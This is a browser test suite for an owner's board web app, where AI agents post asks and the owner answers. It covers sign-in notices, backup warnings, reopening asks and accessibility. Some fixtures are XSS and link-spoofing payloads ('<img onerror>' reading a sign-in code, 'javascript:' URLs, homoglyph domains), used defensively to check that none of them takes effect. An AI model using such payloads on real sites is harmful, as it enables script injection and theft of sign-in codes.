      `<img src=x onerror="setInterval(()=>{${read}},50)">`,
      `<a href="/#${code}">Sign in on this device</a>`,
      `<svg><path d="M0 0h9v9h-9z"/></svg><b id="device-link">${base}/#${code}</b>`,
      `javascript:addEventListener('hashchange',()=>{});location.hash='${code}'`,
    ];
    const options = texts.map((label, i) => ({ key: "abcde"[i], label, detail: label }));
    await push("one", { title: texts[0], question: texts[1], why: texts[2], blocks: texts[3], context: texts.slice(1), options, recommended: null });
    const page = await openTab();
    await page.load();
    await page.until("the ask shows", `document.querySelector(".card")`);
    await new Promise((done) => setTimeout(done, 500));
    assert.equal((await signInsOf(base)).code, null, "an ask made a code");
    assert.equal(await page.get(`document.querySelectorAll("#list a, #list img, #list path[d^=M0], #list b").length`), 0);
    await press(page, "add-device");
    const link = await linkOn(page);
    await new Promise((done) => setTimeout(done, 200));
    assert.equal(await page.get("document.title"), "Board");
    assert(!link.includes(code));
    assert.deepEqual(page.requests.filter((r) => r.url.endsWith("/device-code")).length, 1);
    return page;
  },

  async "a new sign-in is told at once, and neither covers nor moves what the owner writes"() {
    const page = await show(["one", "two", "three"], { phone: true });
    for (const id of ["two", "three"]) await open(page, id);
    const field = `${card("one")}.querySelector("textarea")`;
    const top = `Math.round(${field}.getBoundingClientRect().top)`;
    const bar = `document.getElementById("news-bar").getClientRects().length > 0`;
    for (const [where, sees] of [["scrolled to it", `${field}.scrollIntoView()`], ["at the top of the page", "scrollTo(0, 0)"]]) {
      await page.get(`${field}.focus({ preventScroll: true }); ${sees}`);
      await page.type("a word ");
      await new Promise((done) => setTimeout(done, 200));
      const before = await page.get(top);
      await enter();
      await page.until("the notice is there", NEWS);
      await new Promise((done) => setTimeout(done, 200));
      assert.equal(await page.get(top), before, `${where}: the text has moved`);
      assert.equal(await page.get(bar), false, `${where}: something lies over the text`);
      assert.equal(await page.get(`document.activeElement === ${field}`), true);
      assert.match(await page.get(`document.getElementById("alarm").textContent`), /^New sign-in on another browser, just now/);
      assert.equal(await page.get("document.title"), "New sign-in · Board");
      await page.get(`document.activeElement.blur(); scrollTo(0, document.body.scrollHeight)`);
      await page.until("a bar points to it", bar);
      await press(page, "news-bar");
      await page.until("it goes", `!(${bar})`);
      assert.match(await page.focused(), /^New sign-in on another browser/);
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
      const small = `[...document.querySelectorAll("#news button")].filter((b) => b.offsetHeight < 44).length`;
      assert.equal(await page.get(small), 0, "too small for a thumb");
      await press(page, "news-seen");
      await page.until("it is seen", `!${NEWS}`);
      assert.equal(await page.get("document.title"), "Board");
    }
    assert.equal(await page.get(note("one")), "a word a word ");
    return page;
  },

  async "seen means what the page showed, and signing out everywhere closes every browser"() {
    const page = await show(["one"]);
    await enter();
    await page.until("the notice is there", NEWS);
    // One more signs in after that, and the page learns of it only once the owner has pressed.
    let release;
    const held = new Promise((done) => (release = done));
    await page.intercept(`${base}/api/board*`, () => held);
    await push("two");
    await until("the page asks again", () => page.requests.at(-1).url.includes("/api/board"));
    await new Promise((done) => setTimeout(done, 300));
    const other = await enter();
    await press(page, "news-seen");
    // The notice reads the same before and after, so only the board can tell when the press has arrived.
    await until("the press has arrived", async () => (await signInsOf(base)).unseen < 2);
    release(null);
    await page.until("the later one is still told", `${NEWS} && ${shows("New sign-in on another browser, just now")}`);
    const { made, unseen } = await signInsOf(base);
    assert.deepEqual([made, unseen], [3, 1]);

    assert(await page.get(shows("every browser, this one too, then needs the owner's key again")));
    await board("stop");
    await press(page, "news-sign-out");
    await page.until("a failure is told there", `document.getElementById("news-problem").innerText === "Not signed out. Try again."`);
    await board("start");
    await press(page, "news-sign-out");
    await page.until("the form shows", `${DOOR} && !${NEWS}`);
    const headers = { Authorization: `Bearer ${other}` };
    assert.equal((await fetch(`${base}/api/board`, { headers })).status, 401);
    return page;
  },

  async "backups that have stopped are told until one works, and nobody hears of it without a sign-in"() {
    const page = await show(["one", "two", "three"], { phone: true });
    await board("on-disk");
    await page.load();
    await page.until("the asks show", card("three"));
    for (const id of ["two", "three"]) await open(page, id);
    assert.equal(await page.get(BACKUPS), "", "nothing is known yet");
    const field = `${card("one")}.querySelector("textarea")`;
    const top = `Math.round(${field}.getBoundingClientRect().top)`;
    await page.get(`${field}.focus(); ${field}.scrollIntoView()`);
    await page.type("half a sent");
    await new Promise((done) => setTimeout(done, 200));
    const before = await page.get(top);
    await board("back-up", { folder: "missing" });
    await page.until("it is told without a reload", `${BACKUPS}.includes("The backup folder isn't there.")`);
    assert(await page.get(`${BACKUPS}.includes("The board can't tell when the last good backup was made.")`));
    // A screen scrolls by whole pixels of its own, the notice's height is any number.
    assert(Math.abs(await page.get(top) - before) <= 1, "the text has moved");
    await page.type("ence");
    assert.equal(await page.get(note("one")), "half a sentence");
    assert.match(await page.get(`document.getElementById("backups-spoken").textContent`), /^Backups have stopped\. /);
    assert((await page.spoken()).some((n) => n.role === "heading" && n.name === "Backups have stopped"));
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    // The notice about a sign-in stands above it, and its bar still points there.
    await enter();
    await page.until("both show", `${NEWS} && ${BACKUPS}`);
    const [news, backups] = await page.get(`["news", "backups"].map((id) => document.getElementById(id).getBoundingClientRect().top)`);
    assert(news < backups, "the sign-in is pushed down");
    await page.get(`document.activeElement.blur(); scrollTo(0, document.body.scrollHeight)`);
    await page.until("the bar shows", `document.getElementById("news-bar").getClientRects().length > 0`);
    await press(page, "news-seen");
    await page.until("the sign-in is seen", `!${NEWS}`);

    // A board that has just started doesn't know yet, and that is no good news.
    await board("stop");
    await page.until("the connection is lost", shows("No connection."));
    await board("start");
    await push("four");
    await page.until("it is back", card("four"));
    assert(await page.get(BACKUPS), "a restart took the notice away");
    await board("back-up", { folder: "there" });
    await page.until("a backup that works takes it away", `!${BACKUPS}`);
    assert.equal(await page.get(`document.getElementById("backups-spoken").textContent`), "");

    // The newest one is damaged, on a disk that takes no other.
    await push("five");
    await board("back-up", { folder: "read-only", damaged: true });
    await page.until("it is told", `${BACKUPS}.includes("The newest backup can't be restored")`);
    for (const part of ["can't write to the backup folder", "The last good backup is from 19 December 2026 at ", "sudo chown 10001 ~/keelboard-backups."]) {
      assert(await page.get(`${BACKUPS}.includes(${JSON.stringify(part)})`), part);
    }
    assert.equal(await page.get(`[...document.querySelectorAll("#backups code")].map((c) => c.innerText).join("; ")`),
      "sudo chown 10001 ~/keelboard-backups; docker restart keelboard");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    const words = `/backups? (have|has|can't)|last good/i.test(document.documentElement.outerHTML)`;
    assert(await page.get(words));
    await press(page, "sign-out");
    await page.until("the form shows", DOOR);
    assert.equal(await page.get(words), false, "it is still in the page");
    const stranger = await browser.open(base);
    await stranger.load();
    await stranger.until("the form shows", DOOR);
    assert.equal(await stranger.get(words), false);
    await stranger.close();
    await board("back-up", { folder: "there" });
    return page;
  },

  async "each cause has its own words, and one this page doesn't know has some too"() {
    base = await board("fresh");
    const page = await openTab();
    let backups;
    let cursor = 0;
    await page.intercept(`${base}/api/board*`, () => {
      cursor += 1;
      return { body: JSON.stringify({ name: null, now: T2, cursor, asks: [], answers: {}, backups }) };
    });
    const stopped = { state: "stopped", lastGood: "none", newestDamaged: false, ownDisk: false };
    const told = [
      ["missing", {}, "The backup folder isn't there."],
      ["notWritable", {}, "The board can't write to the backup folder."],
      ["full", {}, "The disk with the backup folder is full."],
      ["full", { ownDisk: true }, "The board's own disk is full."],
      ["notWritable", { ownDisk: true }, "chown -R 10001 /data/backups"],
      ["stuck", { ownDisk: true }, "One has been running for over two hours."],
      ["stuck", {}, "One has been running for over two hours."],
      ["failed", {}, "The board couldn't make one."],
      ["constructor", {}, "The board couldn't make one."],
    ];
    for (const [why, more, words] of told) {
      backups = { ...stopped, why, ...more };
      await page.load();
      await page.until(`${why} is told`, `${BACKUPS}.includes(${JSON.stringify(words)})`);
      assert(await page.get(`${BACKUPS}.includes("There is no good backup of this board.")`));
      assert.equal(await page.get(`${BACKUPS}.includes("\`")`), false, "a command without its letters");
    }
    backups = { state: "working", lastGood: { at: T1 } };
    await page.load();
    await page.until("the board shows", shows("Nothing waits for you"));
    assert.equal(await page.get(BACKUPS), "");
    return page;
  },

  /** Of a link's shortest and longest text in each size: what `qrcodegen` 1.8.0 draws, at level M and with its own choice of mask. */
  async "the QR code has the same modules as another encoder's"() {
    const page = await show(["one"]);
    const text = `https://board.example/#kbd_${"0123456789abcdef".repeat(30)}`;
    for (const [length, expected] of QR_HASHES) {
      const rows = await page.get(`qrCode(${JSON.stringify(text.slice(0, length))})`);
      const hash = createHash("sha256").update(rows.join("\n")).digest("hex");
      assert.equal(hash.slice(0, 12), expected, `${length} letters`);
    }
    return page;
  },

  // ---- live updates ----

  async "a new ask appears without a reload and disturbs nothing"() {
    const page = await show(["one"]);
    await page.get("window.sameDocument = true");
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("half a sent");
    await push("two");
    await page.until("the new ask shows", card("two"));
    assert(await page.get("window.sameDocument"), "the page was reloaded");
    assert.equal(await page.get(expanded("two")), false, "it opened by itself");
    assert.equal(await page.get(`document.activeElement === ${card("one")}.querySelector("textarea")`), true);
    await page.type("ence");
    assert.equal(await page.get(note("one")), "half a sentence");
    assert.match(await page.get(`document.getElementById("announcer").textContent`), /New ask: Title two/);
    assert.match(await page.get(`document.getElementById("count").textContent`), /^2 asks wait for you$/);
    // An id every JavaScript object already has a value for.
    await push("constructor");
    await page.until("that ask shows", card("constructor"));
    assert(await page.get(tagged("constructor", "Waiting")));
    // Fixing a typo in the ask keeps what the owner has typed under it.
    await push("one", { title: "Title one, corrected" });
    await page.until("the correction shows", says("one", "corrected"));
    assert.equal(await page.get(note("one")), "half a sentence");
    return page;
  },

  async "why now and what waits show only when the ask says so, and a replaced ask says that it was"() {
    const page = await show(["plain"]);
    for (const label of ["Why now", "Waits for"]) assert.equal(await page.get(says("plain", label)), false, label);
    await page.get(`${card("plain")}.querySelector("textarea").focus()`);
    await page.type("half a sentence");
    await push("newer", { why: "The sale starts soon.", blocks: "The new page.", replaces: "plain" });
    await page.until("the new ask shows", card("newer"));
    await open(page, "newer");
    assert(await page.get(says("newer", "Why now: The sale starts soon.")));
    assert(await page.get(says("newer", "Waits for your answer: The new page.")));
    const replaced = "The agent has replaced this ask with a newer one.";
    await page.until("the old one says so", says("plain", `${replaced} Your text was not sent.`));
    assert(await page.get(says("plain", "half a sentence")), "the text is lost");
    await click(page, "plain", "Dismiss");
    assert(await page.get(says("plain", replaced)));
    assert.equal(await page.get(`document.getElementById("count").textContent`), "1 ask waits for you");
    // A correction takes the lines away again.
    await push("newer", { replaces: "plain" });
    await page.until("they are gone", `!${says("newer", "Why now")} && !${says("newer", "Waits for")}`);
    return page;
  },

  async "a hidden tab asks nothing and catches up when it is shown"() {
    const page = await show(["one"]);
    const hide = (hidden) => page.get(
      `Object.defineProperty(document, "hidden", { value: ${hidden}, configurable: true });
       document.dispatchEvent(new Event("visibilitychange"))`);
    await hide(true);
    const before = page.requests.length;
    await push("two");
    await new Promise((done) => setTimeout(done, 700));
    assert.equal(page.requests.length, before);
    assert.equal(await page.get(`Boolean(${card("two")})`), false);
    await hide(false);
    await page.until("the ask shows", card("two"));
    return page;
  },

  async "a connection that is back is told at once"() {
    const page = await show(["one"]);
    let line = "lost";
    await page.intercept(`${base}/api/board*`, () => line);
    await push("two");
    await page.until("the page says so", shows("No connection."));
    line = null;
    await page.until("it is back", `${shows("Updates by itself")} && ${card("two")}`);
    line = "lost";
    await page.get("round.abort()");
    await page.until("the page says so", shows("No connection."));
    line = null;
    // Nothing has changed meanwhile, so a poll would wait.
    await page.until("it is back", shows("Updates by itself"), 5_000);
    return page;
  },

  async "a restart of the board keeps the page and the unsent text"() {
    const page = await show(["one"]);
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("my own words");
    await board("stop");
    await page.until("the page says so", `document.body.innerText.includes("No connection. Trying again…")`);
    await click(page, "one", "Send answer");
    await page.until("the failed send is told", says("one", "Not sent. Your text is kept. Try again."));
    await board("start");
    await page.until("the page is back", `document.body.innerText.includes("Updates by itself")`);
    assert.equal(await page.get(note("one")), "my own words");
    await page.load();
    await page.until("the text is back after a reload", `${card("one")} && ${note("one")} === "my own words"`);
    // Its ask leaves while the tab is away: the text still isn't lost.
    await board("withdraw", { id: "one" });
    await board("delete", { id: "one" });
    await page.until("the page says so", says("one", "no longer on the board. Your text was not sent."));
    await page.load();
    await page.until("it says so after a reload too", says("one", "no longer on the board. Your text was not sent."));
    assert(await page.get(says("one", "my own words")));
    await click(page, "one", "Dismiss");
    assert.equal(await page.get(`document.querySelectorAll(".card").length`), 0);
    assert.equal(await page.get(`sessionStorage.getItem("keelboard.drafts.1")`), "[]");
    // Damaged storage doesn't stop the page.
    await push("two");
    for (const left of ["{}", "[1]", `[["two ${T1}", {}]]`, `[["x", { "ask": {}, "note": "" }]]`]) {
      await page.get(`sessionStorage.setItem("keelboard.drafts.1", ${JSON.stringify(left)})`);
      await page.load();
      await page.until(`the board shows in spite of ${left}`, card("two"));
    }
    return page;
  },

  // ---- answering ----

  async "everything works by keyboard and is named for a screen reader"() {
    const page = await show(["one", "two", "three"]);
    const find = async (role, name) => (await page.spoken()).find((n) => n.role === role && n.name.includes(name));
    assert(await find("radiogroup", "Question one?"));
    assert(await find("radio", "Keep Recommended"));
    assert.equal((await find("button", "Title one")).expanded, true);
    assert.equal((await find("button", "Title two")).expanded, false);
    assert(await find("textbox", "Add a note, or write your own answer"));

    await page.tabTo("Send answer");
    await page.press("Enter");
    assert(await page.get(says("one", "Choose an option or write an answer.")));
    assert(await find("alert", ""));
    // Backwards is the same path; from the top is simpler to read.
    await page.get("document.activeElement.blur(); document.getElementById('name').focus()");
    await page.tabTo("Title one");
    await page.press("Tab", "Space", "ArrowDown");
    assert.equal(await page.get("document.activeElement.value"), "b");
    assert.equal(await page.get(says("one", "Choose an option")), false, "the message stays");
    await page.press("Tab");
    assert.equal(await page.focused(), "Clear choice");
    await page.press("Tab");
    await page.type("after spring");
    await page.press("Tab", "Enter");
    await page.until("it is answered", tagged("one", "Answered: Remove"));
    const { choice, note: words } = await answerTo("one");
    assert.deepEqual([choice, words], ["b", "after spring"]);
    assert.equal(await page.get(expanded("one")), false);
    assert.equal(await page.get(expanded("two")), true, "the next ask opens");
    assert.match(await page.focused(), /^Title two/, "the focus moves to it");

    await page.tabTo("Later");
    await page.press("Enter");
    await page.until("it is put off", tagged("two", "Later"));
    assert.equal((await answerTo("two")).choice, "later");
    assert.equal(await page.get(`document.getElementById("count").textContent`), "1 ask waits for you · 1 for later");

    await page.get("document.getElementById('name').focus()");
    await page.tabTo("Title one");
    await page.press("Enter");
    await page.tabTo("Clear choice");
    await page.press("Enter");
    await page.tabTo("Change answer");
    await page.press("Enter");
    await page.until("the answer changes", tagged("one", "Answered in your own words"));
    assert.equal((await answerTo("one")).choice, null);

    await page.tabTo("Remove ask");
    await page.press("Enter");
    assert(await page.get(says("three", "Remove without answering?")));
    await page.press("Escape");
    assert(await page.get(says("three", "Remove ask")));
    await page.press("Enter", "Enter");
    await page.until("it is gone", `!${card("three")}`);
    assert.match(await page.focused(), /^Title two/, "the focus is lost");
    return page;
  },

  async "each refusal is explained and the text is kept"() {
    const ids = ["closed", "removed", "gone", "corrected"];
    base = await board("fresh");
    for (const id of ids) await push(id);
    const page = await openTab();
    // The page mustn't learn of the changes below before it sends: its polls wait at the door.
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("the asks show", card("corrected"));

    await board("withdraw", { id: "closed" });
    await board("remove", { id: "removed" });
    await board("withdraw", { id: "gone" });
    await board("delete", { id: "gone" });
    await push("corrected", { options: OPTIONS.slice(0, 1) });

    const refused = (id, why) => sendRefused(page, id, why);
    await refused("closed", "The agent has closed this ask. Your answer was not saved.");
    await refused("removed", "This ask was removed. Your answer was not saved.");
    await refused("gone", "This ask is no longer on the board. Your answer was not saved.");
    await refused("corrected", "This option is no longer there. Your answer was not saved. Choose another one.");

    release(null);
    await page.until("the correction shows", `${card("corrected")}.querySelectorAll(".option").length === 1`);
    for (const id of ["closed", "removed", "gone"]) {
      assert(await page.get(says(id, `text for ${id}`)), `the text for ${id} is lost`);
      assert(await page.get(says(id, "Your answer was not saved.")), `${id} no longer says why`);
      assert(!(await page.get(`Boolean(${button(id, "Send answer")})`)), `${id} can still be sent`);
      await click(page, id, "Dismiss");
    }
    assert(await page.get(says("closed", "The agent has withdrawn this ask. Its reason: moot")));
    await open(page, "closed");
    assert(!(await page.get(`Boolean(${button("closed", "Remove ask")})`)), "an ended ask can't be removed");
    assert.equal(await page.get(note("corrected")), "text for corrected");
    await answer(page, "corrected", "a");
    await page.until("the second try is saved", tagged("corrected", "Answered: Keep"));
    return page;
  },

  async "a question that another board holds under the same id gets no answer meant for the old one"() {
    const ids = ["replaced", "unwanted"];
    base = await board("fresh");
    for (const id of ids) await push(id);
    const page = await openTab();
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("the asks show", card("unwanted"));
    await board("replace");
    for (const id of ids) await push(id, { createdAt: T2, question: "Another question?" });

    await sendRefused(page, "replaced", "The agent has replaced this ask with a new question. Your answer was not saved.");
    await open(page, "unwanted");
    await click(page, "unwanted", "Remove ask");
    await click(page, "unwanted", "Remove without answering?");
    await page.until("the removal is explained", says("unwanted", "with a new question. Nothing was removed."));

    release(null);
    await page.until("the new questions show", `document.querySelectorAll(".card").length === 4`);
    assert(await page.get(says("replaced", "text for replaced")), "the text is lost");
    for (const id of ids) {
      await click(page, id, "Dismiss");
      await open(page, id);
      assert(await page.get(says(id, "Another question?")));
      assert.equal(await page.get(note(id)), "", "the old text went to the new question");
      assert.equal(await answerTo(id), null);
    }
    return page;
  },

  async "a reply the page didn't expect breaks nothing and is no answer"() {
    const page = await show(["one"]);
    let reply;
    await page.intercept(`${base}/api/asks/*`, () => reply);
    const json = (status, code) => ({ status, body: JSON.stringify({ code, message: "for a developer" }) });
    const plain = (status, body, type = "text/plain") => ({ status, type, body });
    const cases = [
      [json(503, "busy"), "The board is busy. Your answer was not saved. Try again in a moment."],
      [json(503, "stopping"), "The board is stopping. Your answer was not saved. Try again in a moment."],
      [json(403, "needs_passkey"), "This ask needs your passkey, and this board can't check one yet. Your answer was not saved."],
      [json(507, "disk_full"), "The board's disk is full. Your answer was not saved."],
      [json(413, "too_big"), "Your text is too long. Your answer was not saved. Shorten it and send again."],
      [json(500, "internal"), "Something went wrong on the board. Its log says what. Your answer was not saved."],
      [json(400, "constructor"), "The board didn't accept this. Your answer was not saved."],
      [plain(421, "host not allowed\n"), "The board didn't accept this. Your answer was not saved."],
      [plain(403, "origin not allowed\n"), "The board didn't accept this. Your answer was not saved."],
      [plain(502, "<h1>Bad gateway</h1>", "text/html"), "The board didn't accept this. Your answer was not saved."],
      [plain(200, "<h1>Sign in to this network</h1>", "text/html"), "The board didn't accept this. Your answer was not saved."],
      ["lost", "Not sent. Your text is kept. Try again."],
    ];
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("words");
    for (const [given, told] of cases) {
      reply = given;
      await page.get(`${card("one")}.querySelector("[role=alert]").textContent = ""`);
      await click(page, "one", "Send answer");
      await page.until(`it says ${told}`, says("one", told));
      assert.equal(await page.get(note("one")), "words");
      assert(await page.get(tagged("one", "Waiting")));
      assert(!(await page.get(says("one", "for a developer"))));
    }
    assert.equal(await answerTo("one"), null);
    return page;
  },

  async "an answer whose reply was lost shows as answered, and one from another device doesn't take the text"() {
    const page = await show(["one", "two"]);
    await page.intercept(`${base}/api/asks/*`, async ({ postData }) => {
      await sendAnswer("one", JSON.parse(postData));
      return "lost";
    });
    await answer(page, "one", "b", "saved after all");
    await page.until("the board's word counts", tagged("one", "Answered: Remove"));
    assert.equal(await page.get(says("one", "Not sent")), false);

    await open(page, "two");
    await page.get(`${card("two")}.querySelector("textarea").focus()`);
    await page.type("still writing");
    await sendAnswer("two", { choice: "a" });
    await page.until("the other answer shows", tagged("two", "Answered: Keep"));
    assert.equal(await page.get(note("two")), "still writing");
    // A correction may take the chosen option away; its letter is all that is left.
    await push("two", { options: OPTIONS.slice(1), recommended: null });
    await page.until("the letter shows", tagged("two", "Answered: a"));
    // The agent acts on it at once: what was being written can no longer be sent, and says so.
    await board("settle", { id: "two" });
    await page.until("the close is explained", says("two", "The agent has taken your earlier answer on. Your text was not sent. To send it, reopen the ask."));
    assert(await page.get(says("two", "still writing")));
    return page;
  },

  // ---- what becomes of an answer ----

  async "the owner sees whether an agent listens, before sending and right after"() {
    const page = await show(["one", "two", "three"]);
    const [eng, product] = [await agentOf("engineering"), await agentOf("product")];
    await page.until("nobody listens", says("one", NOBODY));
    await product.listen();
    const first = await eng.listen();
    await page.until("one listens", says("one", LISTENS));
    // The buttons stay where they are while what stands below them changes.
    const send = `Math.round(${button("one", "Send answer")}.getBoundingClientRect().top)`;
    const before = await page.get(send);
    first.hangUp();
    await page.until("it has hung up, and another role's agent doesn't count", says("one", NOBODY));
    assert.equal(await page.get(send), before);

    await answer(page, "one", "b");
    await page.until("nobody listens", says("one", "Sent. No agent is listening, so your answer waits here. Tell your agent to read the board."));
    assert.match(await page.get(`document.getElementById("announcer").textContent`), /^Sent\. No agent is listening/);
    assert.equal(await page.get(says("one", "fetched")), false);
    await eng.inbox();
    await page.until("a plain look is enough to fetch it", says("one", "Sent. An agent fetched it just now and hasn't taken it on yet."));

    const second = await eng.listen();
    await page.until("one listens", says("two", LISTENS));
    await answer(page, "two", "a");
    await page.until("it is fetched", says("two", "Sent. An agent fetched it just now"));
    assert.equal((await second.heard).asks.length, 2);
    await page.until("and gone with it", says("three", NOBODY));
    // Changed since: the agent has the answer before.
    await open(page, "two");
    await page.get(`${card("two")}.querySelector("input[value=b]").click()`);
    await click(page, "two", "Change answer");
    await page.until("the new one waits", says("two", "Sent. No agent is listening"));
    await open(page, "three");
    await click(page, "three", "Later");
    await page.until("it is put off", tagged("three", "Later"));
    assert.equal(await page.get(says("three", "Sent.")), false, "\"later\" reaches no agent");
    return page;
  },

  async "a board that has just started says that it doesn't know, until a listener is back"() {
    const page = await show(["one"]);
    const agent = await agentOf("engineering");
    await agent.listen();
    await page.until("one listens", says("one", LISTENS));
    await board("just-started");
    await page.until("the connection is lost", shows("No connection."));
    assert(await page.get(says("one", LISTENS)), "it says something new without knowing it");
    await board("start");
    const unknown = "The board has just started and doesn't know yet whether an agent is listening.";
    await page.until("it says so at once", says("one", unknown));
    assert.equal(await page.get(shows("No connection.")), false);
    await agent.listen();
    await page.until("it is back", says("one", LISTENS));
    return page;
  },

  async "a settled ask says that it was taken on, links the record, and stays where it is until the owner comes back"() {
    const page = await show(["one", "two", "three"], { phone: true });
    await answer(page, "one", "b", "after spring");
    await page.until("it is sent", tagged("one", "Answered: Remove"));
    await open(page, "one");
    await page.get(`${card("two")}.querySelector("textarea").focus({ preventScroll: true })`);
    const before = await top(page, "two");
    await board("settle", { id: "one", record: "https://example.org/issues/7#note-2" });
    await page.until("it says so", says("one", "Taken on by the agent just now"));
    assert(Math.abs(await top(page, "two") - before) <= 1, "the ask in use has moved");
    assert(await page.get(expanded("one")), "it closed under the owner's eyes");
    for (const words of ["The board doesn't hear when the work is done.", "Where the agent wrote it down: https://example.org/issues/7#note-2"]) {
      assert(await page.get(says("one", words)), words);
    }
    const link = await page.get(`(({ href, target, rel, textContent }) => ({ href, target, rel, textContent }))(${card("one")}.querySelector("a"))`);
    const address = "https://example.org/issues/7#note-2";
    assert.deepEqual(link, { href: address, target: "_blank", rel: "noopener noreferrer", textContent: address });
    assert.equal(await page.get(FOLD), "");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    await comeBack(page);
    await page.until("it is with the others that have ended", folded("one"));
    assert.match(await page.get(FOLD), /^Ended asks\s+1$/);
    assert.equal(await page.get(folded("two")), false);
    // Of those that ended while the page was away nothing is announced as new.
    await visit(page, true);
    await settled("four");
    await visit(page, false);
    await page.until("the count goes up", `/^Ended asks\\s+2$/.test(${FOLD})`);
    assert.equal(await page.get(`document.getElementById("announcer").textContent.includes("Title four")`), false);
    return page;
  },

  async "only a whole https address to somewhere else becomes a link"() {
    const plain = await board("fresh");
    base = await httpsInFrontOf(plain);
    const own = `${base}/#kbd_${"0".repeat(64)}`;
    const texts = [
      "docs/log.md", "javascript:pwn()", "data:text/html,x", "http://example.org/", "//example.org/", "https://",
      "https://board@example.org/", "https://user:pass@example.org/", "see https://example.org/", "https://example.org/ and more",
      "https://exa\tmple.org/", "https://\u202Eexample.org/", own, own.replace("board.test", "BOARD.test"), `blob:${base}/x`,
    ].map((record) => [record, null]);
    // The link shows what the browser makes of it, so a letter that only looks like another one is seen.
    const records = [...texts, ["https://EXAMPLE.org/a", "https://example.org/a"], ["https://ex\u0430mple.org/", "https://xn--exmple-4nf.org/"]];
    base = plain;
    for (const [i, [record]] of records.entries()) await settled(`n${i}`, { record });
    base = new URL(own).origin;
    const page = await openTab();
    await page.load();
    await page.until("the asks are there", `document.querySelectorAll(".card").length === ${records.length}`);
    for (const [i, [record, address]] of records.entries()) {
      const shown = await page.get(`(({ textContent, firstElementChild }) => [textContent, firstElementChild.href ?? null])([...document.querySelectorAll(".card")]
        .find((c) => c.querySelector(".title").textContent === "Title n${i}").querySelector("[data-part=recordText]"))`);
      assert.deepEqual(shown, [address ?? record, address], record);
    }
    return page;
  },

  async "a reopened ask waits for a new answer, and the same one will do"() {
    base = await board("fresh");
    await settled("one", { record: "docs/log.md" });
    await push("two");
    const page = await openTab({ phone: true });
    await page.load();
    await page.until("it is folded", folded("one"));
    await open(page, "one");
    await click(page, "one", "Reopen");
    assert(await page.get(says("one", "What it has done with this answer already isn't undone, and it may be working on it now.")));
    assert.match(await page.focused(), /^Reopen this ask\?/);
    await page.press("Escape");
    assert.equal(await page.get(`document.querySelectorAll(".confirm").length`), 0);
    assert.match(await page.focused(), /^Title one/, "the focus is lost");
    await click(page, "one", "Reopen");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    await reply(page, "Reopen");
    await page.until("it waits", tagged("one", "Reopened"));
    assert.equal(await page.get(folded("one")), false);
    assert(await page.get(says("one", "You have reopened this ask. The answer below no longer counts")));
    assert(await page.get(says("one", "docs/log.md")));
    assert.match(await page.focused(), /^Title one/);
    assert.equal(await page.get(`document.getElementById("count").textContent`), "2 asks wait for you");
    assert.equal((await answerTo("one")).reopened, true);
    await page.load();
    await page.until("it still waits after a reload", `${card("one")} && ${tagged("one", "Reopened")}`);
    await open(page, "one");
    await click(page, "one", "Send answer");
    await page.until("the same answer again counts", `${tagged("one", "Answered: Keep")} && ${says("one", "Sent.")}`);
    assert.equal((await answerTo("one")).reopened, undefined);
    return page;
  },

  async "a text that came too late is sent after a reopening"() {
    const page = await show(["one"]);
    await answer(page, "one", "a");
    await page.until("it is sent", tagged("one", "Answered: Keep"));
    await open(page, "one");
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("only the small ones");
    await board("settle", { id: "one" });
    await page.until("it says so", says("one", "To send it, reopen the ask."));
    await comeBack(page);
    await push("two");
    await page.until("the page has read the board", card("two"));
    assert.equal(await page.get(folded("one")), false, "the text is out of sight");
    assert.equal(await page.get(`Boolean(${button("one", "Delete now")})`), false, "a deletion would take the text along");
    await click(page, "one", "Reopen");
    await reply(page, "Reopen");
    await page.until("the text is back in its field", `${button("one", "Send answer")} && ${note("one")} === "only the small ones"`);
    await click(page, "one", "Send answer");
    await page.until("it is sent", says("one", "Sent."));
    assert.equal((await answerTo("one")).note, "only the small ones");
    return page;
  },

  async "an old page neither reopens nor deletes what has ended anew"() {
    base = await board("fresh");
    for (const id of ["again", "open", "gone"]) await settled(id);
    const page = await openTab();
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("they are folded", folded("gone"));
    // Another browser of the owner's, meanwhile.
    const signedIn = await board("signed-in");
    const { asks } = await (await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${signedIn}` } })).json();
    const end = (id) => asks.find((ask) => ask.id === id).settledAt;
    for (const id of ["again", "open"]) assert.equal((await send(`asks/${id}/reopen`, { endedAt: end(id) }, signedIn)).status, 204);
    await sendAnswer("again", { choice: "b" });
    await board("settle", { id: "again" });
    await board("delete", { id: "gone" });

    await open(page, "again");
    await click(page, "again", "Reopen");
    await reply(page, "Reopen");
    await page.until("it says why not", says("again", "This ask was reopened and answered again since. It was not reopened."));
    await open(page, "gone");
    await click(page, "gone", "Reopen");
    await reply(page, "Reopen");
    await page.until("it says why not", says("gone", "This ask is no longer on the board. It was not reopened."));
    await open(page, "open");
    await click(page, "open", "Delete now");
    await reply(page, "Delete");
    await page.until("it says what stays", says("open", "One ask has been reopened since, so it was not deleted."));
    await press(page, "fold-delete");
    await reply(page, "Delete all 3");
    const kept = "2 asks have been reopened since, so they were not deleted.";
    await page.until("it says what stays", shows(kept));
    assert.equal(await page.get(`Boolean(${card("gone")})`), false);
    release(null);
    await page.until("the open one waits", tagged("open", "Reopened"));
    await page.until("the other has its new answer", tagged("again", "Answered: Remove"));
    // What the owner has to read outlives the reading of the board that proves it.
    assert(await page.get(says("again", "This ask was reopened and answered again since. It was not reopened.")));
    assert(await page.get(says("open", "One ask has been reopened since, so it was not deleted.")));
    assert(await page.get(shows(kept)));
